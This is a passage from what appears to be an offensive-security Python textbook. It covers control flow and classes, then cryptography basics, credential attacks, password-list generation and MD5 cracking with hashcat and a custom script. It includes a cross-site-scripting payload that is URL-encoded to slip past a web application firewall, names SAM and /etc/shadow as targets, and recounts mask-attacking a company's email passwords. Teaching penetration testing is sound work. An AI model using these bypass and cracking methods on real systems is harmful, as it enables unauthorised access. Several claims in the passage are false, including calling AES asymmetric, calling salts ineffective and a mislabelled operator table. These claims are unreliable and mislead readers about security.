As we can see, the first line asks the user to enter an integer of their choice. In the second line, we state that if the value is less than 100, the string "Low Value" should be printed. Otherwise, if the value is bigger than 100, the string "High Value" should be printed. We can apply the same condition on strings. For example, if the entered value is equal to a specific sentence, then an output should be printed. We are going to talk more about comparison operators later in this chapter.

# [elif statements](#toc.xhtml_s73a)

The **`elif`** statement is an extension of the if/else statements. This allows us to check multiple expressions. For example, we might want to specify that if the integer is less than 200 but over 100, the string **`Medium Value`** should be printed. This is done as follows:

![](images/Figure-1.16.jpg)

**Figure 1.16:** Code show (elif) statement

The output for the preceding code is as follows:

![](images/Figure-1.17.jpg)

**Figure 1.17:** Show the execution of (elif) statement

As we can see, we have added another condition for the integer value. While we can only have one **`if`** condition and one **`else`** condition, there is no limitation to the number of **`elif`** conditions we can have.

# [for loops](#toc.xhtml_s74a)

`for` loops can iterate over a sequence of numbers using the range function. This means that if we have a range of numbers, we can use a `for` loop to list the number within that range:

![](images/Figure-1.18.jpg)

**Figure 1.18:** Code execution using (for loop))

As we can see, the script prints a list of numbers counting from 0.

# [while loops](#toc.xhtml_s75a)

A **`while`** loop simply repeats the script execution based on Boolean conditions. Boolean conditions are types of data that are based on `true` or `false` statements. A **`while`** loop will keep executing as long as the condition specified is `true`:

![](images/Figure-1.19.jpg)

**Figure 1.19:** Showing the code and the execution of while loops

As you can see here in *[Figure 1.19](#c01.xhtml_fig1_19)*, in the first line we have put 0 as an integer and then we have written a **`while`** condition which indicates any number less than 1111\. We print the number and, after every execution, we add 1\. We can use a **`while`** loop for strings as well.

You may see the same logic when you try to log in to a website with the wrong credentials or if you enter the wrong software serial number. For example:

![](images/Figure-1.20.jpg)

**Figure 1.20:** Showing the code and the execution of login to a website using while loop

As we can see here, in the first line, we leave the credentials empty. In the second line, we indicate that the **`while`** condition is: while the credentials are not equal (**`!=`**) to **`Admin1234`**, the string **`Please Login`** should be printed.

# [Conditional Handlers](#toc.xhtml_s76a)

You may have come across programs that print out errors while or before running; this is due to conditional handlers. Python can handle situations where exceptions or relatively unexpected things occur. This can be achieved by using (try and except clauses) which handle conditions as follows:

![](images/Figure-1.21.jpg)

**Figure 1.21:** Showing the code and the execution of using conditional handlers

As you can see here, we used a **`while`** loop, and then we use (Try Except) which enables you to test run block of code and test the code for errors. We have then asked the user to add an integer as an input. Anything they add will be a valid number in this case. If the user exits the program, it will print out **`Sorry for cancelling`**. There are many handling exceptions, including the following:

*   **`IOError`: If a file cannot be opened.**
*   **`ImportError`: If python cannot find the module we want to import.**
*   **`KeyboardInterrupt`: When the user hits the interrupt key (normally *Ctrl* + *C* or *Ctrl* + *X*) to exit the script.**
*   **`EOFError`: When the** **`input()`** **function hits an end-of-file condition (EOF) without reading any data.**

# [Operators in Python 3](#toc.xhtml_s77a)

Operators compare values and return true or false depending on the result. They are used with statements and loops to execute or not execute a value. Python has many types of operators, such as comparison operators, assignment operators, arithmetic operators, and logical and membership operators.

# [Comparison Operators](#toc.xhtml_s78a)

Comparison operators are used when we want to compare values. The result will return true or **`false`** based on a condition. For example, let's say *P = 5* and *S = 10*. Check the results in the following table:

| **Operator** | **Operator Description** | **Results** |
| == | If p and s are equal, the condition is true | (p == s) is not true |
| != | If p and s are not equal, the condition is true | (p == s) is true |
| > | If p is greater than s, the condition is true | (p > s) is not true |
| < | If p is less than s, the condition is true | (p < s) is true |
| >= | If p is greater than or equal to s, the condition is true | (p >=) is not true |
| <= | If p is less than or equal to s, the condition is true | (p <=) is true |

**Table 1.3:** Comparison Operators

# [Assignment Operators](#toc.xhtml_s79a)

Assignment operators in Python are different from other high languages like C or C++. The **`add`** assignment in Python is written as (variable = variable + 1) which means, "add 1 to this variable,". This can be compared to variable++ in C or C++. This is important when you write exploits because you can use this operator to append multiple hexadecimal values to the same string. Take a look at the following table to see different assignment operators and what they are used for:

| **Assignment action** | **Operator** |
| Set a value to something | = |
| Add a value to the variable on the left, and set the new value to the same variable on the left | += |
| Subtract a value from the variable on the left, and set the new value to the same variable on the left | -= |
| Multiply a value by the variable on the left, and set the new value to the same variable on the left | *= |
| Divide a value by the variable on the left, and set the new value to the same variable on the left | /= |

**Table 1.4:** Assignment Operators

# [Arithmetic Operators](#toc.xhtml_s80a)

Arithmetic operators are used for mathematical operations. We use the + sign for addition, the - sign for subtraction, the * sign for multiplication, and the / for division. For example:

**`A = 5`**

**`B = 10`**

**`print (A+B) = 15`**

# [Logical and Membership Operators](#toc.xhtml_s81a)

Logical and membership operators are based on words instead of symbols. Logical operators simply check if two statements are true or not, providing the result of the true or false condition. Take a look at the following simple code:

**`A = 6`**

**`B = 4`**

**`if A == 6 and B == 4`**

**`print (They are True)`**

**`else:`**

**`print (They are false)`**

As you can see if **`A==6`** and **`B==4`**, the string (They are **`True`**) is printed. Logical operators include **`and`**, **`or`**, and **`not`** which can be used in more complex conditions as well.

Membership operators simply check if a variable is a part of many variables. There are two types of this operator: in and not in. For example:

**`Test = "Python"`**

**`if "Python" in variable:`**

**`print("The Value Python is there")`**

**`else:`**

**`print("The Value Python is not there")`**

As you can see, we have set **`Test`** equal to **`Python`** and used the **`if`** condition with the membership operator **`in`** to check if the **`Python`** variable exists in the sentence or not. If it exists, then it's a true condition, and so it will print **`The Value Python is there`**.

# [Functions in Python 3](#toc.xhtml_s82a)

Functions are blocks of organized code that carry out certain actions. Python functions allow us to repeat these actions many times, without actually repeating the code, by just mentioning the function’s name. We can also edit the function in many different ways every time we use it. For example:

![](images/Figure-1.22.jpg)

**Figure 1.22:** Showing the code and the execution of using the function in Python 3

We start writing the function by mentioning the name of the function. For example, if we want to name our function (test) we write **`def test()`**'

Any data we want to insert should be between the parentheses (()). The values can be integer or string. For example, **`def age (number, number)`**:

![](images/Figure-1.23.jpg)

**Figure 1.23:** Showing how we insert data in our function

# [Comments](#toc.xhtml_s83a)

When we start our Python project, it's crucial to leave comments inside our scripts, especially when we write hundreds of lines and many functions. Comments make the code understandable for those who read it, and also make the code look more elegant. Besides, leaving comments on functions makes it easier to upgrade our script in the future and release a newer version that has more features. To add a comment, we can use # at the beginning of the line before we begin writing our code:

**`(#Project number 1 for testing Vulnerability x Version 1)`**

**`"""`**

**`Author: Yehia Mamdouh`**

**`Date: 2019`**

**`Project: Penetration Testing with Python`**

**`"""`**

# [Classes, Self, and Detractors in Python 3](#toc.xhtml_s84a)

Python is an object-oriented programming language (OOP), which means it focuses on creating patterns of code that can be used many times. As we know, python contains many types of objects, such as lists, dictionaries, strings, integers, and floats.

The following is an example representing the types of objects:

**`>>>Word = "Python"`**

**`>>>Number = 3`**

**`>>> lii = [4,5,6,7]`**

To find out the type of any object, we can write **`type()`**:

**`>>>type(Word)`**

**`<class 'str'>`**

**`>>>type(lii)`**

**`<class 'list'>`**

As you can see, it says **`class`** before indicating the object type, which means that the object is based on a class of lists or strings and that they inherit all the properties and methods of that class. For example, strings, as we have mentioned before, have the upper and lower methods which convert the string to upper case or lower case. Classes are like blueprints that you can define to create custom objects. For example:

![](images/Figure-1.24.jpg)

**Figure 1.24:** Showing how we wrote a class in Python 3

As you can see in the preceding *[Figure 1.24](#c01.xhtml_fig1_24)*, we first need to mention the class name. The first letter must be a capital letter. Then, we write **`self`**, which defines different attributes and methods for the class. Every object we create in that class has these properties and methods. After mentioning our attributes, we assign the class to a variable (**`vari,`**) which means that the class is accessible through that variable. We can destroy the class using the **`__del__()`** destructor, for example:

![](images/Figure-1.25.jpg)

**Figure 1.25:** Show how we access a class by calling a variable

As we can see in *[Figure 1.25](#c01.xhtml_fig1_25)* we have accessed our class by calling our variable (**`go`**) and then we use (**`del`**) to destroy our class.

# [Threading in Python 3](#toc.xhtml_s85a)

Every running program inside a computer creates a process. Inside that process, there are many threads; each of which shares the same virtual address space. Threading allows a program to run multiple operations concurrently in the same process space. There are two modules in Python: thread and threading. They can be used as follows:

![](images/Figure-1.26.jpg)

**Figure 1.26:** Show how we use threads in Python 3

As you can see, we can print the word **`Python`** eight times within the range. If we use a while loop, it would keep printing infinitely until you exit the execution.

# [Conclusion](#toc.xhtml_s86a)

In this chapter, we started by learning about different types of penetration testing and the roles of different teams. We observed different penetration testing tools that are used in the phases from information gathering to exploitation.

In the second part of this chapter, we learned about the basics of Python 3, starting with different variables and how to shift among them. We also learned about different statements and operators; then moved on to learning about python functions and classes.

In the next chapter, we will learn about different types of cryptography and the differences between encoding, encryption, hashing, and obfuscation. We will also learn about types of credential attacks, and look at how to use python to decrypt MD5 hashes and crack zip protected files. Now you have understood what is penetration testing and what is the current methodologies that being used those days in web applications, network, wireless and mobile applications, also we have known about the last tools that are used by penetration testers. After we finish the second part of this chapter, we understood the basic Python programming and we created our first script and can create functions and classes and so we have now gained the knowledge, we need to move to the second chapter.

# [Multiple Choice Questions](#toc.xhtml_s87a)

# [General Questions](#toc.xhtml_s88a)

1.  **True or false:** post-exploitation is part of a vulnerability assessment.
2.  **True or false:** In a red teaming activity, you have prior knowledge of the target scope.
3.  **True or false:** In phishing (Request) Type: The attacker asks the victims for their credentials.
4.  **True or false:** The mission of the Purple Team is to implement defences like IPS and IDS.
5.  **True or false:** The command NMAP -PN -sS 192.168.202.2 uses the ACK scan method.
6.  **True or false:** Inline payload is a type of payload that is divided into two parts.

# [Programming Questions](#toc.xhtml_s89a)

1.  True or false: A while loop repeats the code execution based on a Boolean condition.
2.  True or false: An EOFError indicates that a file cannot be opened.
3.  True or false: The comparison operator >= indicates that if p is less than or equal to s, the condition is true.
4.  Add the missing line that is needed to execute this command: print (Fore.CYAN + "Hello World!\n")
5.  What is the length of the line >>example = "Test your Skills" if we use indexing?

# [A Programming Challenge](#toc.xhtml_s90a)

Brian has a dictionary containing the numbers (10,55,23,5,878,232,112,34,668,33). He doesn't know the numbers, however, and he wants to find out if the number 878 exists in the dictionary or not. Create a Python function that investigates whether the value 878 is present in the dictionary or not and print the result.

# [Further Readings](#toc.xhtml_s91a)

*   **Metasploit: [https://www.offensive-security.com/metasploit-unleashed/](https://www.offensive-security.com/metasploit-unleashed/)**
*   **NMAP: [https://nmap.org/book/firewall-subversion.html](https://nmap.org/book/firewall-subversion.html)**
*   **Maltego: [https://docs.paterva.com/en/user-guide/](https://docs.paterva.com/en/user-guide/)**
*   **Python Modules Guide: [https://docs.python.org/3/tutorial/modules.html](https://docs.python.org/3/tutorial/modules.html)**

# [CHAPTER 2](#toc.xhtml_c02)

# [Cracking with Python](#toc.xhtml_c02)

When checking the strength of a target’s password and username, hackers consider passwords and authentications as the first step. For example, the default username or password for many devices or web applications is (root) - (admin). So, they use a password cracking method to gain access to the system. Furthermore, password cracking is a way to escalate privileges when you are inside a network. In the real world, when software providers install new software or implement new hardware inside an organization’s network, they don't change the default credentials of the device or the software. In particular, large networks consist of many devices such as routers, switches, applications, and so on. Also, many applications’ passwords are stored without proper protection - either without using hashing or using a very weak hash method such as MD5.

In this chapter, we will learn about the types of the crypto world and the differences between encoding, encryption, hashing, and obfuscation. We will also learn about the types of credential attacks and when to use them. Then, we will go to the practical side of things and explore how to generate usernames and passwords using Python. In addition, we will cover the way to decrypt MD, and crack zip-protected files using Python.

# [Structure](#toc.xhtml_s92a)

In a nutshell, we will cover the following topics in this chapter:

*   Types of crypto world
*   Types of credential attacks
*   How to attack passwords with Python?

# [Objectives](#toc.xhtml_s93a)

By the end of this chapter, we will be able to understand the types of the crypto world (encoding, hashing, encryption, and obfuscation) and we will understand the difference between them and their purpose. You will be able to understand the difference between offline and online credentials attacks. In the practical part of this chapter, you will be able to create scripts that generate usernames and passwords, also you will get hands-on creating scripts that can crack MD5, SHA1, and zip protected files.

# [Types of Crypto World](#toc.xhtml_s94a)

Encryption, encoding and hashing: you may think that these are similar terms; it is sometimes easy to get their meanings mixed up. However, each of them is used for a different purpose and has a different attack method. Bearing this in mind; let's discuss the differences between them in the following sections.

# [Encoding](#toc.xhtml_s95a)

Encoding uses one cipher text that is produced for each plain text. This cipher uses a format that is already publicly available for anyone to use. This format is used to encrypt and decrypt the text at the same time. The idea behind encoding is that it transforms the data into another format, ensuring that it's able to be properly consumed. It's not about keeping the text confidential as in the case with encryption.

The first invented character encoding was the **American Standard Code for Information Interchange** (**ASCII**). This uses 128 different alphanumeric characters which combine numbers 0 to 9, letters A to Z and special characters (), +, -. For example, if we want to convert a sentence like (Python script is powerful) to ASCII, it will be (80 121 116 104 111 110 32 83 99 114 105 112 116 32 105 115 32 80 111 119 101 114 102 117 108). You can easily understand ASCII and how the characters are converted by reading ASCII table from **[http://www.asciitable.com](http://www.asciitable.com)**.

Our web browsers also understand encoding. For example, we have the Unicode Transformation Format (UTF-8) which is supported by all browsers. For example, you can convert a simple URL like (**[https://www.python.org/](https://www.python.org/)**) into UTF-8 (https%3A%2F%2Fwww.python.org%2F).

Encoding is also a technique used by penetration testers when they conduct web application assessments to bypass web application firewalls (WAF's). For example, if we want to send a cross-site-scripting payload like this (<script>alert(11)</script>), the web application firewall will block the request which holds that payload; but if we encode the payload to be like that (%3Cscript%3Ealert%2811%29%3C%2Fscript%3E), it will bypass the web application firewall. Encoding is also used in **Local File Inclusion** (**LFI**) vulnerability and many other web application vulnerabilities.

There are many encoding methods used such as (hex, base64, ROT13, Binary). We are going to discuss in detail about encoding and how it is used in web application assessments in *[Chapter 9, Attack Web Application with Python](#c09.xhtml)*. We can familiarize it with how characters are formatted when we use encoding through this URL: **[https://www.asciitohex.com/](https://www.asciitohex.com/)**

# [Encryption](#toc.xhtml_s96a)

Encryption is a technique that encodes messages that are usually transferred through the internet using an algorithm that allows only authorized people to access the data. Data always refers to plain-text which is transferred between browsers and servers. For example, credentials and banking information. Encryption is used to protect data from being stolen. There are two types of encryption algorithms: symmetric and asymmetric.

# [Symmetric Encryption](#toc.xhtml_s97a)

Symmetric is an old algorithm technique that uses one secret key to encrypt and decrypt information. The key usually consists of random letters, numbers, or words. The main disadvantage of it is that if two people or hosts use symmetric encryption, then both of them must know the secret key that encrypts and decrypts the messages:

![](images/Figure-2.1.jpg)

**Figure 2.1:** Symmetric Encryption Design

Symmetric keys have many flaws that have been discovered. For example, **Rivest Cipher** (**RC4**) has weaknesses in its encryption ciphers that potentially enable criminals to access sensitive information; yes, it is very hard to abuse the weaknesses but it's still there. Another disadvantage of symmetric encryption is that the company must store the key because if it is lost, they can't retrieve it. So, they go for another solution which is using the key only once for encryption and decryption, and then the next time they want to encrypt they will use or generate a different key.

An example of the asymmetric encryption is Advanced Encryption Standard (AES) 128 – AES 256 - RC4 - RC5.

# [Asymmetric Encryption](#toc.xhtml_s98a)

Asymmetric encryption is a new method and security enhancement of symmetric encryption which uses two keys to encrypt and decrypt public data and private keys. The public key is available for anyone to use if he/she wants to send any message, but the private key is kept secret so you are the only one who can use it:

![](images/Figure-2.2.jpg)

**Figure 2.2:** Asymmetric Encryption Design

In asymmetric encryption, we use the public key for encryption and the private key for decryption. Nowadays, the asymmetric key is used by many services such as **Secure Shell** (**SSH**), OpenPGP, and **Secure Sockets Layer** (**SSL**)/**Transport Layer Security** (**TLS**). This uses both symmetric and asymmetric encryption. They are also used a lot over internet communications channels. For example, when you open a website with https://, it establishes an asymmetric connection. Your web browser then transfers the public key of the SSL/TLS certificate, which is already installed in the visited website, that encrypts the data, and then the private key which only exists in the website server decrypts the data. Examples of asymmetric encryption include **Rivest–Shamir–Adleman** (**RSA**), **Digital Signature Algorithm** (**DSA**), Diffie-Hellman, and El Gamal.

# [Hashing](#toc.xhtml_s99a)

Hashing simply involves transferring characters into hashes. Characters are usually represented as usernames and passwords; so, the value of these characters is exactly the value of the hash which represents the original value.

The purpose of using hashing by companies or users is to retrieve the credentials faster from the database when they log in, and also to ensure security and prevent malicious users from data tampering. Normally, the credentials are stored as cleartext in databases, and so hashing ensures security for the stored credentials. So, if any criminal gains access to any kind of database, he/she cannot use the stored credentials as they are hashed and not in clear text.

Hashing always has a fixed length no matter what the length of the credential is. For example, if we take message Digest 5 (MD5), which is a digest algorithm used for hashing and it's always 128 bit, MD5 length is 32 characters. So, if we convert the word (Python) to MD5, it will be (a7f5f35426b927411fc9231b56382173); and if we convert the words (Python Script1), it will be (ee21a2771071f5cc1e5bdb7376207ca8). As we can see, one word was converted to a 32-character length, and two words were also converted to 32 characters.

Some hashing methods suffer from weaknesses that threaten the security of the data, one of which is MD5\. We consider MD5 as a simple hashing method that is not secure enough to protect stored credentials. Once the credential is hashed, we cannot revert the original value if we don't know the credential; but we can crack it. For example, databases sometimes contain some hashes of common words that can be easily reachable or can be cracked with the SQLMAP tool. Alternatively, we can easily crack those hashes using the brute-force method.

Salts, which are random data used to protect hashes, are not effective for two reasons. Firstly, if salts are short or easy to guess, they can easily be cracked. Secondly, hashes’ salts are being stored in databases in clear text that can be easily readable by criminals. You can use (**`openssl`**) to generate MD5 passwords with salts in Linux. For example, open your terminal and type this command: **`“openssl passwd -1 -salt admin123 PASSWORD”`**. The output will be **`"$1$admin123$wQtFUDqcah46fdVGUh4hU0"`**.

MD5 has another security issue which is hash collisions. Hash collisions are when two files have different content but have the same hash value, and the result will be the same fingerprint which allows the criminals to create either multiple input sources to MD5 or simply two executable files: one of these files is malicious and will have the same MD5 fingerprint as the original innocent file. The same issue also exists in the **Secure Hashing Algorithm** (**SHA1**). Other more secure methods are available such as SHA256, SHA512, and Whirlpool as they are using a random salt generation method.

# [Obfuscation](#toc.xhtml_s100a)

Obfuscation is usually used in coding and is used to make the code harder to understand or be copied in case it's reverse-engineered. Obfuscation is used in web applications or binaries; so, the attacker will face an obstacle in understanding the code functions. In addition, it is used to protect the software from bypassing a license or to discover a vulnerability.

Obfuscation is not like encryption. We can say that obfuscation is like encoding in the sense that it can revert the original code, but it's just an obstacle for the hackers, not the full protection that the hacker needs to bypass. Obfuscation is used by Java, Python, IOS, C, C++, .NET applications and many other languages. There is many obfuscation techniques used; one of them is (String Encryption) which hides the variables inside the program and restores them only when needed.

The following screenshot is an example of JavaScript code before and after obfuscation:

![](images/Figure-2.3.jpg)

**Figure 2.3:** Obfuscation JavaScript

As we see in *[Figure 2.3](#c02.xhtml_fig2_3)* we have our original JavaScript code and we used online obfuscation (**https://obfuscator.io”/**).

# [Types of Credential Attacks](#toc.xhtml_s101a)

When we talk about credential attacks, it comes to mind that password attacks use the brute force method, which is not the only method being used. Credentials are the gate for developers or network administrators to modify when implementing new features, and to maintain the applications, network devices, or services. However, it's also an entryway for criminals to gain access and fully control the application or the network. We mean by credentials not only passwords but also usernames. There are two types of credentials attacks: online credential attacks and offline credential attacks.

# [Online Credentials Attacks](#toc.xhtml_s102a)

When criminals use online credential attacks, they target the same web application interface that the developer uses to access the application or services (such as FTP and SSH). In many cases, the main target is the passwords only as many applications and services use the default username and they only change the password. The method being used for attacking online passwords is the brute-force attacks. The brute force method is based on trying to guess the password by using password combinations (password lists); which will be successful if the target host password is weak such as Admin123 - Password12, and so on. However, the issue with online credentials attacks is that these are noisy and leave many logs of potential log in attempts.

Another method that is being used in online credential attacks is (Dictionary Attack) which attacks the target password using word lists, and tries to find if the targeted password matches a word in a word list. This should also be a successful attack if the password being used is a common word or is seven characters or less. We will talk about services and applications’ brute-forcing attacks using Python in more detail in *[Chapter 3, Services and Applications Brute-Forcing with Python](#c03.xhtml)*.

# [Offline Credentials Attacks](#toc.xhtml_s103a)

Offline credentials attacks require the attacker to gain access to the system, as offline credential attacks target password hashes that are stored in the system. Once the attacker gains access to the targeted system, the first thing he/she will look for is the **Security Account Manager** (**SAM**) file in Windows, or /**`etc/shadow`** file on Linux. Furthermore, user's hashes can be extracted from databases in case a web application is vulnerable to SQL-Injection vulnerability. However many other web application vulnerabilities can gain access to SAM or shadow files such as path traversal-local file inclusion and other web application vulnerabilities.

Guessing passwords using a brute-force attack in offline credentials attacks is not that effective unless the target is using a very weak password, something like (123456 – or password1). However, if the target application or service is using a password that consists of 8 or more characters (including lower case - upper case - symbols - numbers) like Pyth0n!3@2019, it will take 7 months to crack it according to Kaspersky. We may choose the Dictionary attack method which compares the stolen password hashes with every word in the list and checks if the 2 hashes are matching. However, this only works if the target host is using a common password.

There is another attack which is called a Hybrid Attack which combines the brute-force and the dictionary attacks. For example, let’s say we are using a password that consists of 8 characters, the first 4 characters of the password are letters while the other 4 characters are 4 random numbers: such as john1234 - adam4349, sara7487, and so on. If we want to crack that password using brute force, then we will put the first 4 characters in a dictionary full of different names, and then we will use a brute-force that will attack the last 4 numbers by setting all possibilities of these numbers. However, that case is going to work only if you understand the password requirements. Hybrid attacks can work in both an online and offline credentials attack.

Another method of attacking credentials is called **Mask Attack** which is used when a part of the password is fixed and the other part is a combination of 3 or 4 random characters consisting of letters or numbers. In this case, the brute-force method is used on the random part which is the 3 or 4 random characters (such as admin0001, admin0002 and ending with admin9999); so, we brute force the 4 numbers after admin. Mask attack is also used in both online and offline credential attacks.

This is one of the real-life examples that I have witnessed: I conducted a VAPT on one of the companies’ online services and I ended up reaching their outlook mail, I have gathered all online corporate emails. I have figured out the employee's emails and passwords consist of 2 parts: the first part is fixed, which is the company name and the first letter was capital, the second part was 4 random numbers. For example: (Company1345). The best method I used to crack their mail passwords is the mask attack which enabled me to have access to all their emails. When looking at the previously mentioned example, the password consisted of 10 characters; upper and lower case letters and numbers. It seemed to be a strong password as it consists of more than 8-character numbers, capital, and small letters, but the logic of the password requirements are weak.

Offline credentials attacks are not only conducted against applications and services. They are also conducted against protected files such as PDF, Zip, Word and Excel files. Again, this requires the attacker to already have access to the system and to have stolen those protected files.

# [Attack Passwords with Python](#toc.xhtml_s104a)

As we know from different methods used in online and offline credential attacks, the first thing that attackers must have to be able to crack passwords using any method is a proper and strong password list so they can use it in the dictionary, mask, or hybrid attacks.

In the next section, we will learn about how to create a Python script that can generate usernames and passwords so that we can use them in our credential attacks.

# [Generate Usernames and Passwords](#toc.xhtml_s105a)

We are going to start by writing a Python script that can generate passwords. The first thing you need to think about before creating any code is what this code will do and what functionalities it will have. Our Python script will generate a lowercase password with 8 characters, and save the output to a text file on our disk so that we can use it later on with any method for credential attacks.

The first step in our code is to import our modules. The first module we are going to import is a (random) module that can produce random generations. The second module is a (**`string`**) module that contains various constants of strings based on ASCII, and can generate lower and upper case letters, numbers and special characters. The last module is (**`os.path`**) which handles many functions of (read), (write) and (save) files on disk:

![](images/Figure-2.4.jpg)

**Figure 2.4:** First part of our script – Generate 8 length Lowercase

After importing the modules, we create a function to generate 8-character passwords: in line 10, we set password variable to generate ASCII lower case characters which will be chosen randomly from (**`abcdefghijklmnopqrstuvwxyz`**).

In line 11, we use the method (**`random.choice`**) to choose a character from (**`string.ascii_lowercase`**) and then add it to the variable using the **`join`** method.

In line 13, we set the variable (**`passy`**) as equal to (**`passwordGenerate`**) function with argument 8 so we can use that variable later on when saving the password to file. Finally, line 14 is used for printing the password to the screen:

![](images/Figure-2.5.jpg)

**Figure 2.5:** Second part of our script – Save 8 Length Lowercase to file

In the second part of the script, we need to save the password we generated into a text file. In line 16, we have to mention the path that the text file needs to be saved at. In line 17, we create a variable name and set it to **`input`** so we can save the text file under any name we want.

In line 18, we use module (**`os.path`**) to write files on our disk and to be able to combine the file path and file name and save as text using the join method. In line 19, we have to refer to the variable as (w) which means writing or saving the file and vice versa: if we want to read or load a file we will use (r) instead of (w). Finally, in line 20 we write the file and mention (**`str`**) to be saved as a string. Without mentioning the (**`str`**), this will be an error as it will be defined as a tuple:

![](images/Figure-2.6.jpg)

**Figure 2.6:** Results of our script – Generate 8 Length Lowercase

As we can see, we run our script which printed out the randomly generated password and saved it to a text file.

If we want to generate an upper case or a combination of upper and lower case letters we can use (**`string.ascii_letters`**):

![](images/Figure-2.7.jpg)

**Figure 2.7:** Script generating Upper and Lower Case – 8 and 10 Length

As we can see, we used (**`string.ascii_letters`**) to generate a combination of upper and lower case characters; and in lines 10 and 11 we generated one password that consists of 8 characters in addition to the second password which consists of 10 characters.

Let's say we want to generate a password consisting of specific letters. For example, we have a company’s name (**`domain.com`**) and want to generate passwords that consist only of the company’s letters:

![](images/Figure-2.8.jpg)

**Figure 2.8:** Script Generate passwords from custom characters

As we can see in the preceding code in line 7, we just replaced the ASCII method and put the characters from which the passwords will generate. Python gives us the ability to add numbers along with the passwords or just numbers only.

If we want to generate a combination of letters and numbers using ASCII method, we can change line 7 and put the following (**`password = string.ascii_letters + string.digits`**). We added special characters too, so line 7 will be:

**`(password = string.ascii_letters + string.digits + string.punctuation).`**

Some web applications use secret tokens as a password of authentication; so generating a normal word list will not be effective. Therefore, we need to generate secret tokens. In Python 3, there is a module called (**`Secrets`**) that generates secure random tokens.

As we can see in the following code, we imported (**`Secrets`**) module. In lines 8 and 9, we used (**`secrets.token`**) method to generate secret tokens.

In line 13, we have replaced (**`random.choice`**) with (**`secrets.` `choice`**), and so it should print random characters (upper, lower and special characters). Finally, we printed out secret tokens that are limited to 8 characters only:

![](images/Figure-2.9.jpg)

**Figure 2.9:** Script generate secret Words

Let's make it more practical to generate a strong word list that we can use later in our cracking attack. So, our script will automatically generate several passwords of choice and save them as a text file:

![](images/Figure-2.10.jpg)

**Figure 2.10:** Script generate passwords and save them in a txt file

As we see in the code above, we imported our modules, and in line 5 we mentioned the types of passwords we wanted to generate; letters or digits. In line 7, we wrote a file called (**`wordlist.txt`**) for the password to be saved inside it, while in line 8 we used (**`for`** loop) and **`range()`** functions which accept an integer and return a range of objects. In our code, we specified (20) as the number of passwords we want to generate.

In line 9, we used (**`for`** loop) and (**`random.sample`**) method, which returns length list from a sequence, along with (**`random.radint`**) which returns random integers. Inside the brackets, we put 8,8 as the minimum and maximum password length which you can change according to your needs. In line 10, we used assignment operators += so we can add more passwords until it prints 20 of them. From lines 11 to 14, we wrote our password on the file and saved it:

![](images/Figure-2.11.jpg)

**Figure 2.11:** Password list generated by script [Figure 2.10](#c02.xhtml_fig2_10)

Now we printed our password list which can be used in our penetration testing process.

# [Crack MD5 with Python](#toc.xhtml_s106a)

MD5 hashing is an old and weak hashing method that is still being used nowadays by many companies and large corporations. It is used to protect stored passwords, especially the ones stored inside databases. We are going to create MD5 hashes in any given Linux operating system by using bash scripting languages, and we are going to crack them as shown in the following screenshot:

![](images/Figure-2.12.jpg)

**Figure 2.12:** Generate MD5 hashes using bash

We will use bash scripting languages to create MD5 hashes on Linux so we can get familiar with how the MD5 hashes look like.

The command is **`echo -n "password"`** which gives and prints an MD5 hash. This command is used to remove any new lines that are added to the end of the password.

The **md5sum** mentions the encryption type, tr -d removes characters like spaces or hyphens. So, let's take our hashes and crack them using `hashcat`:

![](images/Figure-2.13.jpg)

**Figure 2.13:** Cracking MD5 hashes using hashcat

Here, we used (**`-a`**) which specifies attack mode 0 in **`hashcat`**, and uses the default word list in Kali Linux as well as (**`--force`**) that overrides speed loss:

![](images/Figure-2.14.jpg)

**Figure 2.14:** hashcat output

As we can see now, the **`hashcat`** gives us the results of our MD5 hashes. Before going on to crack MD5 hashes, we will create a small script that generates MD5 hashes:

**`import hashlib`**

**`print(hashlib.md5("Hack with python3".encode('utf-8')).hexdigest())`**

We imported **`hashlib`** which deals with many hashes secure and algorithms like MD5, SHA1, and SHA256 and so on. Here, we printed out the **`hashlib`** function choosing the MD5 algorithm along with the string that we want to convert into MD5. Now let’s try to generate a hash with a secure salt:

**`import crypt`**

**`generate = crypt.crypt("Hack with python3",'$1$Python3')`**

**`print (generate)`**

**`>> $1$Python3$b5R0ovkRhMVIgSnInOuhB.`**

We imported (crypt) module that implements and handles the **`crypt(3)`** routine it implements one way DES encryption, UNIX systems use this algorithm to store passwords. There are many methods we can use in the (crypt) module, but we choose the (**`crypt.crypt`**) method which can generate 2 characters of salts and 13 characters for the hash.

**`import crypt`**

**`generate = crypt.crypt('python3', crypt.mksalt(crypt.METHOD_MD5))`**

**`print (generate)`**

**`$1$VuyG57Kb$4QfXm5dmZP8rYziILbU/6/`**

In this code, we apply the MD5 method which generates 8 characters for salt and 22 characters for the hash based on the MD5 function. We can change to any other hash function by just replacing the MD5 with any other method such as SHA256.

Now we are going to create a Python script that will crack the MD5 hashes using word lists that are the same as **`hashcat`**. We will break the script into many parts so we can understand how the logic works:

![](images/Figure-2.15_Part-1.jpg)

**Figure 2.15:** Part 1 – Script Crack MD5 using the word list

In the first part of our preceding code, we imported three modules; two of them are essential: (**`hashlib`**) which deals with many hash secure and algorithms, and (**`sys`**) which deals with Python run-time environment. The last one is (**`colorama`**) which is an optional module to give us colored printed results.

In line 8, we had to create a (**`md5crack()`**) function that will have variables and arguments needed to crack MD5 hashes. In line 10, we called out the type of algorithm (**`hashlib.md5()`**) that needs to be cracked and set to **`md5crack`** variable. In line 11, we had to write (**`print ("")`**) which is used if you want to print a break-line. Furthermore, in lines 11 and 12, we asked the user to use the name of the text file that contains the hash and the name of the list file that contains passwords. Then we used (**`try`**) that tests our code for any errors and (**`expect`**) that handles any kind of errors.

In line 15, we wrote a function to open the hash file (and in this case the hash file must be in the same folder of the code). If the hash file is in another folder, then you should mention the path of that file.

From lines 16 to 18, we used (except IOError) which deals with file reading error, and the program should exist in line 19 in case the program received a wrong file name.

In line 22, if we input the hash file name correctly, it will read the lines or the hashes inside our text file. In line 23, we read everything inside the file as a single string and removed any new lines. From lines 25 to 30, we implement the same logic for the word-list file as both of them need to be read by our code so that our script can compare them:

![](images/Figure-2.15_Part-2.jpg)

**Figure 2.15:** Part 2 - Script Crack MD5 using the word list

The actual cracking occurred in the second part of our script. In line 34, we used the **`for`** loop for (**`wordlistfile`**) which reads our passwords list, while in line 35 we called out the algorithm type. In line 36, we read the file as a string and removed new lines.

In line 37, (**`md5crack.update`**) means it's updating the hash object which updates the hash input by adding a new string, while the second part of the line (**`line.encode “utf-8”`**) converts Unicode strings into bytes.

